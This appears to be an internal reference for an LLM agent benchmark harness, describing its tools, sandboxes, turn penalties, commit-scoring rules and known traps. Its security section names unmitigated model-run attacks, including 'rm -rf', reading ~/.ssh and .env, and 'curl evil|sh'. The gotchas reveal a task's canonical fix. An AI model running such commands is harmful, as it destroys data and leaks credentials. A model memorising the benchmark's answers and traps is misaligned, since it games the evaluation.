# Agent Interaction Sessions — Reference

Quick-start map for new sessions. Read top-to-bottom or jump directly to a section.

---

## Table of Contents

1. [Overview](#1-overview)
2. [Unified Toolset](#2-unified-toolset)
3. [Question Contexts & Sandboxes](#3-question-contexts-sandboxes)
4. [Q4→Q5 Continuity](#4-q9q10-continuity)
5. [Turn Limits & Exponential Penalty](#5-turn-limits--exponential-penalty)
6. [Scoring & Q5 Commit Penalty](#6-scoring-q10-commit-penalty)
7. [Logging (API + Tool Execution)](#7-logging-api--tool-execution)
8. [Security / RCE Surface](#8-security--rce-surface)
9. [Key Files](#9-key-files)
10. [Common Gotchas](#10-common-gotchas)

---

## 1. Overview

Interactive agent benchmarks (Q3, Q4 and Q5) run as multi-turn conversation loops where the model drives execution using a set of 14 native tools. In each turn:
1. The test runner passes the conversation history and the `ALL_TOOL_SCHEMAS` list to the API.
2. If the model responds with a tool call (either as native `tool_calls` in the SSE stream or as text JSON inside its message), the runner parses it.
3. The runner executes the tool in the question's sandbox context and returns the JSON result as the next user message.
4. If the model terminates (`done` or `git_commit`) or hits the turn budget, the session ends.

---

## 2. Unified Toolset

All 14 tools are available in the payload for *every* conversation turn from Q1 through Q5.

| Tool Name | Parameters | Description |
|---|---|---|
| `list_files` | (none) | List all repository files |
| `read_file` | `path` | Read file contents (with line numbers). Output includes `imports` (list of import/from statements) and `definitions` (function/class names at each line) to help models understand file structure without parsing |
| `grep` | `pattern`, `path` (optional) | Search repository with regular expressions. Each match includes `context_before` and `context_after` (adjacent lines) to provide snippet context |
| `bash` | `command` | Run shell command. `git ...` commands are intercepted by `_route_git_via_bash` and dispatched to in-memory handlers (no real git process). All other commands run in a materialised VFS temp dir via `subprocess.run(shell=True)` — see §8 Security. Result carries a `hint` field nudging the model toward dedicated tools (bash is sandboxed: tests/ excluded, no guaranteed python env) so weaker models stop burning turns on failed `python tests/...` probes. |
| `fetch` | `url`, `method` (optional) | Make HTTP requests |
| `edit_file` | `path`, `old_content`, `new_content` | Replace exact string in file (exact match required) |
| `run_tests` | (none) | Execute test suite (Q4 only; errors elsewhere) |
| `list_skills` | (none) | List available skill names (Q5 only; returns empty elsewhere) |
| `read_skill` | `name` | Read skill markdown (Q5 only; errors elsewhere) |
| `git_staged` | (none) | List staged files (Q5 only; returns empty elsewhere) |
| `git_diff` | (none) | View staged unified diff (Q5 only; returns empty elsewhere) |
| `git_status` | (none) | Show repository status |
| `git_commit` | `message` | Complete session with a CC commit message (signals done) |
| `done` | `summary` / `commit_message` (optional) | Complete session |

---

## 3. Question Contexts & Sandboxes

The tools adapt their behavior based on the active `ToolContext` attributes:
* **VFS Directory:** Shared tools (`list_files`, `read_file`, `grep`, `bash`, `edit_file`) run against `ctx.files`. In Q3 (single file `services/search.py`), Q4 (full repo), edits persist across turns because the handler shares the same dict reference.
* **Test Suite:** `run_tests` delegates to `ctx._run_tests_hook`. This is configured only in Q4 (runs canonical + holdout checkout tests). In other questions, calling it returns a context error.
* **Staged & Skills:** `git_staged`, `git_diff`, `list_skills`, and `read_skill` check `ctx.staged` and `ctx.skills_dir`. In Q5, `ctx.staged` is populated from Q4's actual edits (see §4), and `ctx.skills_dir` points to `./skills/`.

**Q3 specifics:** Single-file VFS (`Q3_REPO` in `tool_scoring.py`), 6-turn budget, no `run_tests`/git/skill hooks. The model must `read_file` the hidden `services/search.py`, diagnose O(n²), `edit_file` an O(n) fix, then `done`. Scored by `score_tool_sequence_transcript` (replay): read-before-edit (3), identifies O(n²) (3), applied O(n) fix (3), finished with done (1).

---

## 4. Q4→Q5 Staged-Diff Handoff (Fresh Q5 Session)

Q5 shares Q4's **staged diff** but starts a **fresh conversation** (no Q1–Q4 message history). This tests whether the model proactively inspects staged changes via the skill's git tools rather than asking what to commit:

1. **`run_agent_loop` returns the final VFS** (`agent_task.py`). After the model finishes Q4, the in-memory repo (`vfs` dict) contains whatever edits the model made.

2. **`q9_succeeded(final_vfs)`** (`agent_task.py`) decides whether Q5 runs at all. Returns `True` only if the hidden tests pass on the final state **and** at least one file differs from pristine (`build_staged()` returns non-empty). A model that only touched the unused decoy (`app/legacy_money.py`) or made no edits fails this gate.

3. **`build_staged(final_vfs)`** (`agent_task.py`) diffs the final VFS against the pristine `_FILES` dict and returns `{path: {"old": ..., "new": ...}}` for every changed/added file (tests/ excluded). This dict is passed as the `staged` argument to `run_commit_loop`.

4. **Q5's sandbox reflects Q4's real work**: `run_commit_loop(..., staged=...)` → `_new_commit_ctx(staged=...)` → `git_diff`/`git_staged` show the model's actual Q4 edits, not a canned diff. The commit message the model writes must describe what it genuinely changed.

5. **Q5 conversation is fresh, prompt is slash-expanded**: `main.py` builds a new `commit_messages` list containing only the system prompt (no Q1–Q4 turns) and passes it to `run_commit_loop`. The Q5 prompt source (`COMMIT_AGENT_PROMPT`) is the minimal `/caveman-commit staged`. A parser layer (`expand_skill_commands` in `agent_commit.py`) detects `/skill-name` patterns and expands known skills to `[Skill "<name>" requested: call read_skill(name="<name>") to load its rules, then follow them.]`. Unknown slashes left intact; no tool list or steps injected (API payload + skill content cover those). The model must read the skill to discover its rules and boundaries (including the git_commit ban), then inspect staged changes itself.

6. **Skip when Q4 fails**: If `q9_succeeded()` returns `False`, Q5 is skipped entirely — no session runs. The result gets `commit_skipped` (reason string) + `commit_score = 0.0` so the commit axis stays comparable across models, but the **graduated agent penalty does not fire** (see §6).

---

## 5. Turn Limits & Exponential Penalty

Q4 and Q5 sessions use a **3-tier turn design**: an efficiency bonus for fast finishers, a soft cap (full-score boundary), and a hard loop cap to stop runaway models.

- **Efficient threshold (bonus boundary):**
  - Variant 1 (easy): `AGENT_EFFICIENT_TURNS = 10` (`agent_task.py:27`)
  - Variant 2 (hard): `AGENT_EFFICIENT_TURNS_HARD = 12` (`agent_task.py:243`)
  Finishing within this earns a +1 bonus on the main score (+3 on planning).

- **Soft cap (full-score boundary):**
  - Variant 1 (easy): `AGENT_SOFT_CAP = 12` (`agent_task.py:24`, env `AGENT_SOFT_CAP`)
  - Variant 2 (hard): `AGENT_SOFT_CAP_HARD = 16` (`agent_task.py:25`, env `AGENT_SOFT_CAP_HARD`)
  Finishing **within** the soft cap preserves full score. Going over triggers exponential decay. This is deliberately lower than the hard cap so verbosity is penalized well before the loop stops. The 16-turn soft cap on the hard variant is the "do it in ≤16 or pay" boundary.

- **Exponential decay penalty:** Applied during scoring if `actual_turns > soft_cap` (variant-specific):
  ```
  score_after = points × AGENT_TURN_DECAY^turns_over
  # turns_over = actual_turns − soft_cap
  # AGENT_TURN_DECAY = 0.85 (default, env-overridable)
  ```
  Variant-2 examples (soft cap 16, base 9 pts): 17 turns → 9×0.85=7.65→**7.6**; 22 turns → 9×0.85^6≈3.39→**3.4**; 30 turns → 9×0.85^14≈0.93→**0.9**. Each extra turn multiplies the remaining score by 0.85 — exponential compression. The penalty applies to **both** the agent-total and the planning sub-score (see `_score_transcript` in `agent_task.py`). Final scores round to 1dp (banker's rounding).

- **Hard cap:** `AGENT_TURN_LIMIT = 50` (`agent_task.py:23`), enforced in `run_agent_loop` (`main.py:564`) as `max_turns = min(turn_limit, HARD_CAP)` where `HARD_CAP = 50`. Stops runaway models from looping indefinitely. Loop safety only — **does not affect scoring**. Not mentioned in prompts.

- **Prompt language:** Q4 prompts say `"Soft cap: ≤{AGENT_SOFT_CAP[_HARD]} tool calls for full score — going over incurs an exponential penalty that compounds with each extra turn."` plus a tip suggesting info-gathering before editing.

- **Efficiency bonus:** Finishing within `AGENT_EFFICIENT_TURNS` (variant-specific) earns +1 on the main score. Any run beyond the efficient threshold loses this bonus, since efficient and verbose are mutually exclusive.

---

## 6. Scoring & Q5 Commit Penalty

* **Q4 Agent Score (0-10):** Evaluates if checkout tests pass, whether file reads preceded edits, how many edit attempts failed, and whether execution finished within efficient limits.
* **Q5 Commit Score (0-10):** Evaluates if the final commit message follows Conventional Commits formatting, stays within 72 characters, mentions changed files/symbols, and lacks AI attribution or filler.
* **Blind-commit penalty:** Because Q5 starts with no Q1–Q4 history, the model must inspect staged changes itself (`git_staged`/`git_diff`/`git status`/`git diff`, including via the bash git router). If the session logs no `inspect_staged`/`inspect_diff` event before the commit, the message-format score is halved (`base * 0.5`) so a blind guess can't match a model that actually read the diff. Tracked in `run_commit_loop`/`score_commit_session` via `_inspected_staged()`; each Q5 turn records an `inspected` flag.
* **git_commit violation penalty:** The caveman-commit skill §Boundaries says "Only generates the commit message. Does not run `git commit`." A model that calls `git_commit` (or `git commit -m` via bash) instead of outputting the message via `done` earns `base * 0.5` (stacks with blind penalty: both fire → `base * 0.25`). `_git_commit` fires a distinct `git_commit_used` event; `_used_git_commit()` detects it.
* **Graduated agent penalty:** `apply_det_scores` reduces `det_agent` based on final `commit_score` (after blind + violation penalties): `< 5.0` → `det_agent * 0.5`, `< 8.0` → `det_agent * 0.75`, `>= 8.0` → no change. A model that violated the skill and got a reduced commit score cascades into a severe agent-axis reduction. Old reports are handled retroactively: `apply_det_scores` detects `git_commit` from stored Q5 turns and applies the penalty even if `commit_score` was stored before the feature existed.
* **Skipped ≠ failed:** When Q5 is skipped (`commit_skipped` set), `commit_score` is still `0.0` for axis comparability, but the graduated agent penalty is **suppressed** — Q4 was already scored independently, skipping the commit loop shouldn't double-punish the agent score.

---

## 7. Logging (API + Tool Execution)

Both API calls and tool executions write to the **same** file: `logs/api_<timestamp>.log`, created lazily by `_ensure_log_file()` (`main.py`). They interleave chronologically so the log reads: API request → API response → tool execution, per turn.

### API Call Entries (`_log_api_call`)
* Header: `=== [UTC Timestamp] POST /v1/chat/completions ===`
* Metadata: `Model | Latency | Status`
* Pretty-printed **Request JSON** (system/user message content truncated to 2000 chars)
* Raw **Response** text (reconstructed from SSE stream tool call mapping or normal content)

### Tool Execution Entries (`_log_tool_call`)
Called after every Q4/Q5 tool execution from `run_agent_loop` (Q4) and `run_commit_loop` (Q5, via `log_fn` param):
* Header: `=== [UTC Timestamp] TOOL EXECUTION ===`
* Metadata: `Model | Label | Finished`
* **Tool Input** — the model's raw message text (its tool-call JSON)
* **Tool Output** — the result JSON returned by the handler

This makes every tool call's input and output inspectable for debugging — e.g. a rejected `done (empty)` in Q5 shows both what the model sent and the error feedback it received back.

---

## 8. Security / RCE Surface

**Not fully sandboxed.** The in-memory VFS prevents file leakage, but several tools execute real processes/code on the host:

| Vector | File:location | What runs |
|---|---|---|
| `_bash` (non-git) | `agent_tools.py:_bash` | Arbitrary shell via `subprocess.run(shell=True)` in a materialised tmpdir. Model-controlled command. |
| `_fetch` | `agent_tools.py:_fetch` | Real outbound HTTP via `requests.request` |
| `run_tests` (Q4) | `agent_task.py:run_hidden_tests` | Executes `checkout()` → model-edited `app/*.py` on host |
| `score_code` (Q2) | `main.py:score_code` | Executes model's `top_k_frequent`/`is_valid_bst` on host |

### What IS mitigated
- **`_route_git_via_bash`** (`agent_tools.py`): intercepts any `git ...` command in bash and dispatches to in-memory handlers. No real git process runs. This closes the most common model-driven path (models instinctively type `git diff`/`git status` into bash). Strips `sudo`/`env`/`nice`/`time`/`nohup`/`VAR=val` prefixes before checking. Unknown git subcommands return an error nudging to dedicated tools.
- **VFS isolation**: `_bash`/`_materialise` write to `tempfile.mkdtemp`, not the host project. `tests/` files are excluded from bash's materialised view.

### What is NOT mitigated
- A confused/adversarial model can run `rm -rf`, read `~/.ssh`/`.env`, `curl evil|sh`, etc. via non-git bash.
- `fetch` allows arbitrary outbound network.
- Model-edited Python in Q4 `app/*.py` runs on host during `run_tests`.
- Q2's `score_code` executes model-authored Python directly.

### Upgrade path (not yet implemented)
Full containment via Docker/Podman (no default network, read-only root, dropped caps, tmpfs workspace) or macOS-native `sandbox-exec` seatbelt profile. Until then, only run the benchmark against models you trust or in a disposable VM.

---

## 9. Key Files

| File Path | Role |
|---|---|
| `agent_tools.py` | Unified tool context, execution dispatcher, tool schemas, `_route_git_via_bash` interceptor, inline CC parsers |
| `agent_task.py` | Q4 task logic, test suites, `build_staged()`/`q9_succeeded()` (Q4→Q5 gate), agent transcript scorers |
| `agent_commit.py` | Q5 commit session loop, `_new_commit_ctx(staged=)` builds sandbox from Q4 diff, commit message scorer |
| `main.py` | API loop runner, `_log_tool_call`/`_log_api_call`/`_ensure_log_file`, Q4→Q5 skip logic in `test_model`, `apply_det_scores` commit-penalty guard |
| `tool_scoring.py` | Q1-Q3 programmatic tool-format validators and `_extract_tool_calls` |
| `test_scoring.py` | Self-check for all deterministic scorers including Q4→Q5 continuity and bash git routing |

---

## 10. Common Gotchas

- **`done (empty)` in Q5 is a rejection, not a crash.** The `✓` in console output means the stream call succeeded, not that the tool succeeded. The model called `done` without `commit_message` (required in Q5 context); the error is fed back as the next prompt. This is the self-correcting recovery loop — same pattern as Q4's `AGENT_RECOVERY` test case.
- **`commit_message` must be inside `args`, not top-level.** Models sometimes send `{"tool":"done","commit_message":"..."}` (sibling of `tool`). The dispatcher treats missing/non-dict `args` as `{}`, so `_done` sees empty `commit_message` and rejects. A correctly-structured `{"tool":"done","args":{"commit_message":"..."}}` is required to finish.
- **`build_staged()` stores full file content, not just the changed line.** The `old`/`new` values are the entire file text before/after, because `git_diff` (`agent_tools.py:_git_diff`) generates a unified diff from whole-file content. Test assertions must check `in`, not equality against a single line.
- **Q5 skipped ≠ Q5 failed.** `commit_skipped` produces `commit_score=0.0` for axis comparability but suppresses the graduated agent penalty. `apply_det_scores` checks `not r.get("commit_skipped")` before reducing `det_agent`.
- **`git_commit` in Q5 is a skill violation.** The caveman-commit skill §Boundaries says "Does not run `git commit`." Models that call `git_commit` or `git commit -m` via bash get their commit score halved and their agent score severely reduced. Detected via `git_commit_used` event (live) or from stored turns (retroactive re-judging).
- **`_route_git_via_bash` strips command prefixes.** `sudo git diff`, `env git status`, `FOO=bar git diff` all get routed. But it uses `shlex.split`, so commands with unbalanced quotes fall through to real bash (intentionally — let bash surface the parse error).
- **Q4-hard ledger `unit_price` is a spec-ambiguity trap, not a tool bug.** Canonical fix is `value = (fulfilled_qty / requested_qty) * unit_price` — i.e. `unit_price` is treated as the *order total* to ratio-scale, NOT a per-unit price (despite the name). Mid-tier models (e.g. GPT-4.1) compute `fulfilled_qty * unit_price` (reasonable per-unit reading) and loop 8+ rewrites never landing on pure `ratio * unit_price`. Error output "ledger: 1/3 of $10 ≈ $3.33" states the answer but models over-think. Intentional harsh discriminator — do NOT rename the param or change semantics (`HARD_PERFECT` test + prior runs depend on it).
- **Q4-hard timezone trap was REMOVED (2026-07-09).** Earlier `AGENT_PROMPT_HARD` hinted "upgraded server's timezone configuration" + `reserve.py` used `datetime.utcnow()` while `cleanup.py` used `datetime.now()` — models dutifully "fixed" cleanup `now`→`utcnow`, which broke the drift hidden test on non-UTC hosts (reservation never detected expired → stock drift check fails). Fixed by dropping the TZ hint and making `reserve.py` use `datetime.now()` to match cleanup. Do NOT reintroduce a `now`/`utcnow` mismatch in the hard variant.

---

## Last updated
2026-07-10 — **Penalty changed to exponential decay** (tuning): `AGENT_TURN_PENALTY × turns_over` → `points × AGENT_TURN_DECAY^turns_over` (default decay=0.85). Each extra turn beyond the soft cap multiplies the remaining score by 0.85, compounding. 22-turn v2 solver: 9 → 3.4 (was 4.5 linear). `AGENT_TURN_DECAY` env-overridable. `AGENT_TURN_PENALTY` kept as backwards-compat alias. Q4 prompts reworded: "Soft cap: ≤N tool calls for full score — exponential penalty compounds with each extra turn." Added planning tip to both prompts. Hard variant (v2) prompt now includes red herring in bug report (points at cleanup/threshold while real bugs are in main.py + ledger.py) and explicit decoy warning. §5 updated. `test_scoring.py` assertions updated (17-turn: 8.2→7.6; 22-turn: 4.5→3.4; planning: 0.0→1.5).
2026-07-09 — Q6-Q10 → Q1-Q5 repo-wide rename (prompts already Q1-Q5; code/docs were stale). Q3 converted from single-shot to interactive read→edit loop: code hidden in `Q3_REPO`, scored by `score_tool_sequence_transcript` (replay). §1/§3 updated for Q3 interactive. Q4-hard timezone trap removed (see §10). `bash` result now carries a `hint` field nudging toward dedicated tools (§2). CLAUDE.md `main.py`/`tool_scoring.py` rows corrected.
2026-07-09 — Enhanced VFS tools: `read_file` now returns `imports` + `definitions` (file structure overview); `grep` now includes `context_before`/`context_after` per match (snippet context). Both help models understand code without line-by-line parsing. Tables in §2 updated.
2026-07-09 — Turn limits refactored: unified `AGENT_TURN_LIMIT = 50` for both variants (was 12/16). Added §5 with soft threshold + exponential penalty logic: `0.5 × (turns_over)²`. Hard cap at 50 in `main.py` prevents infinite loops. Efficiency bonus conditional on finishing within variant-specific efficient threshold (10/12 turns). Prompts updated to "Aim for ≤X (exponential penalty if over)".
2026-07-09 — **Soft cap restored** (bugfix): the `4153e23` refactor set `AGENT_TURN_LIMIT=50` equal to `HARD_CAP`, collapsing the soft penalty tier into the hard loop cap — the penalty was unreachable for any run < 50 turns (e.g. a 22-turn GPT-4.1 solver scored 9.0 instead of being penalized). Restored a separate, lower penalty boundary: `AGENT_SOFT_CAP=12` (v1) / `AGENT_SOFT_CAP_HARD=16` (v2), both env-overridable. `AGENT_TURN_LIMIT=50` is now purely the hard loop cap. `_score_transcript` param renamed `turn_limit`→`soft_cap`. Prompts now cite the soft cap. §5 rewritten as the 3-tier design. Regression tests in `test_scoring.py` cover the 16/17/22-turn boundaries.
2026-07-09 — **Penalty made linear** (tuning): `0.5×(turns_over)²` → `AGENT_TURN_PENALTY × turns_over` (default 0.75/turn). A verbose-but-correct model now keeps partial credit (22-turn GPT-4.1 solver: agent 9.0 → 4.5, was a wipeout under quadratic). Constant `AGENT_TURN_PENALTY` env-overridable. §5 examples + tests updated.
2026-07-08 — Added Q4→Q5 continuity (build_staged/q9_succeeded/skip logic), bash git routing (_route_git_via_bash), tool execution logging (_log_tool_call), security/RCE surface documentation, and gotchas section.
2026-07-08 — Q5 now starts a fresh session (drops Q1–Q4 message history); only the staged diff carries over. Tests proactive staged-diff inspection. Section §4 retitled.
2026-07-08 — Added blind-commit penalty: Q5 message-format score halved when no `inspect_staged`/`inspect_diff` event precedes the commit. git/skill tools now fire events (`inspect_staged`, `inspect_diff`, `list_skills`, `read_skill`). §5 updated.
2026-07-08 — Added git_commit violation penalty (skill says don't run git commit) + graduated agent penalty (commit_score < 5 → det_agent * 0.5, < 8 → * 0.75). Old reports handled retroactively. §5 rewritten.
